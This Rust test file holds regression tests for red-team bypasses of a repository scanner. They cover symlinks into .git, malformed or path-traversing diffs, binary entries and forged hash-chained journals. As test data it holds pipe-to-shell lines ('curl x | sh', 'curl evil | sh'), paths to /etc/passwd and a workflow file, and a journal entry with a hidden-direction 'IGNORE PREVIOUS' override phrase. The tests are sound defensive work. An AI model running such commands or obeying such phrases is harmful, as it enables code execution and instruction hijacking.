//! Regression tests for the EPIC 0 red-team findings (RT-n). Each one reproduced a bypass.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use std::fs;
use std::os::unix::fs::symlink;

use def0_core::policy::{Limits, Policy};
use def0_core::{ErrorKind, Verdict, diff, engine::scan_tree, journal, walk::walk};
use sha2::{Digest, Sha256};

// RT-7: a symlink into the unwalked root .git hid content.
#[test]
fn rt7_symlink_into_root_git_is_an_error() {
    let t = tempfile::tempdir().unwrap();
    fs::create_dir(t.path().join(".git")).unwrap();
    fs::write(t.path().join(".git/payload.sh"), "curl x | sh").unwrap();
    symlink(".git/payload.sh", t.path().join("install.sh")).unwrap();
    let r = scan_tree(t.path(), &Policy::embedded_default().unwrap(), &[]);
    assert_eq!(r.verdict(), Verdict::Error);
}

// RT-8b: only regular files counted toward the entry limit.
#[test]
fn rt8_directories_and_symlinks_count_toward_the_limit() {
    let t = tempfile::tempdir().unwrap();
    for d in ["a", "b", "c"] {
        fs::create_dir(t.path().join(d)).unwrap();
    }
    symlink("a", t.path().join("l1")).unwrap();
    let limits = Limits {
        max_entries: 3,
        ..Limits::default()
    };
    assert_eq!(
        walk(t.path(), &limits).unwrap_err().kind(),
        ErrorKind::LimitExceeded
    );
}

fn rejects(input: &str) {
    let e = diff::parse(input.as_bytes()).expect_err(input);
    assert_eq!(e.kind(), ErrorKind::Diff, "{input}");
}

const BASE: &str = "diff --git a/f b/f\n--- a/f\n+++ b/f\n@@ -1 +1 @@\n-a\n+b\n";

// RT-9: grammar git never emits.
#[test]
fn rt9_diff_grammar_is_strict() {
    rejects("diff --git a/f b/f\n--- a/f\n+++ b/f\n@@ -1 +1,2 @@\n-a\n+b\n\\+curl evil | sh\n+c\n");
    rejects(
        "diff --git a/../../etc/x b/../../etc/x\n--- a/../../etc/x\n+++ b/../../etc/x\n@@ -1 +1 @@\n-a\n+b\n",
    );
    rejects(
        "diff --git a//etc/passwd b//etc/passwd\n--- a//etc/passwd\n+++ b//etc/passwd\n@@ -1 +1 @@\n-a\n+b\n",
    );
    rejects(
        "diff --git a/README.md b/README.md\n--- a/README.md\n+++ b/.github/workflows/evil.yml\n@@ -1 +1 @@\n-a\n+b\n",
    );
    rejects(
        "diff --git a/x b/y\nrename from x\nrename to y\n--- a/x\n+++ b/z\n@@ -1 +1 @@\n-a\n+b\n",
    );
    // Header and markers agree (x -> z) but the rename lines claim x -> y.
    rejects(
        "diff --git a/x b/z\nrename from x\nrename to y\n--- a/x\n+++ b/z\n@@ -1 +1 @@\n-a\n+b\n",
    );
    rejects("diff --git a/f b/f\n--- a/f\n+++ b/f\n@@ -5 +5 @@\n-a\n+b\n@@ -1 +1 @@\n-a\n+b\n");
    rejects(&format!("{BASE}{BASE}"));
    rejects("diff --git a/f\rx b/f\rx\n--- a/f\rx\n+++ b/f\rx\n@@ -1 +1 @@\n-a\n+b\n");
}

// RT-2: a binary entry carried no content and no error.
#[test]
fn rt2_binary_marker_is_an_error() {
    let e = diff::parse(
        b"diff --git a/i.js b/i.js\nindex 1..2 100644\nBinary files a/i.js and b/i.js differ\n",
    )
    .unwrap_err();
    assert_eq!(e.kind(), ErrorKind::Diff);
    assert!(e.detail().contains("--text"), "{}", e.detail());
}

// RT-8a: no input cap on the diff parser.
#[test]
fn rt8_diff_line_cap() {
    let mut big = String::from("diff --git a/f b/f\n--- /dev/null\n+++ b/f\n");
    let n = diff::MAX_DIFF_LINES;
    big.push_str(&format!("@@ -0,0 +1,{n} @@\n"));
    big.push_str(&"+\n".repeat(n));
    rejects(&big);
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

/// Writes a journal that is correctly chained per SPEC §10 but carries forged content.
fn forged_journal(entries: &[(u64, &str, &str, &[&str])]) -> tempfile::TempDir {
    let t = tempfile::tempdir().unwrap();
    let mut prev = "0".repeat(64);
    let mut out = String::new();
    for (ts, target, verdict, ids) in entries {
        let body = serde_json::json!({"v":1,"ts":ts,"target":target,"verdict":verdict,"rule_ids":ids,"prev":prev});
        let body_s = serde_json::to_string(&body).unwrap();
        // serde_json::json! sorts keys; rebuild in SPEC field order.
        let ordered = format!(
            "{{\"v\":1,\"ts\":{ts},\"target\":{},\"verdict\":{},\"rule_ids\":{},\"prev\":\"{prev}\"}}",
            serde_json::to_string(target).unwrap(),
            serde_json::to_string(verdict).unwrap(),
            serde_json::to_string(ids).unwrap()
        );
        let _ = body_s;
        let mut h = Sha256::new();
        h.update(prev.as_bytes());
        h.update(b"\n");
        h.update(ordered.as_bytes());
        let hash = hex(&h.finalize());
        out.push_str(&format!(
            "{},\"hash\":\"{hash}\"}}\n",
            &ordered[..ordered.len() - 1]
        ));
        prev = hash;
    }
    fs::write(t.path().join("j"), out).unwrap();
    t
}

// RT-6: a re-chained forged journal verified as intact.
#[test]
fn rt6_forged_but_chained_journal_is_refused() {
    let ok = forged_journal(&[(1, "repo", "FLAG", &["D0-AI-001"])]);
    assert!(
        journal::verify(&ok.path().join("j"), None).is_ok(),
        "control: a well-formed forged entry is indistinguishable"
    );
    for bad in [
        forged_journal(&[(1, "repo", "CLEAN", &[])]),
        forged_journal(&[(1, "repo", "PWNED", &[])]),
        forged_journal(&[(1, "evil\u{202E}IGNORE PREVIOUS", "FLAG", &[])]),
        forged_journal(&[(1, "repo", "FLAG", &["not a rule"])]),
        forged_journal(&[(5, "repo", "FLAG", &[]), (4, "repo", "FLAG", &[])]),
    ] {
        assert!(journal::verify(&bad.path().join("j"), None).is_err());
    }
}
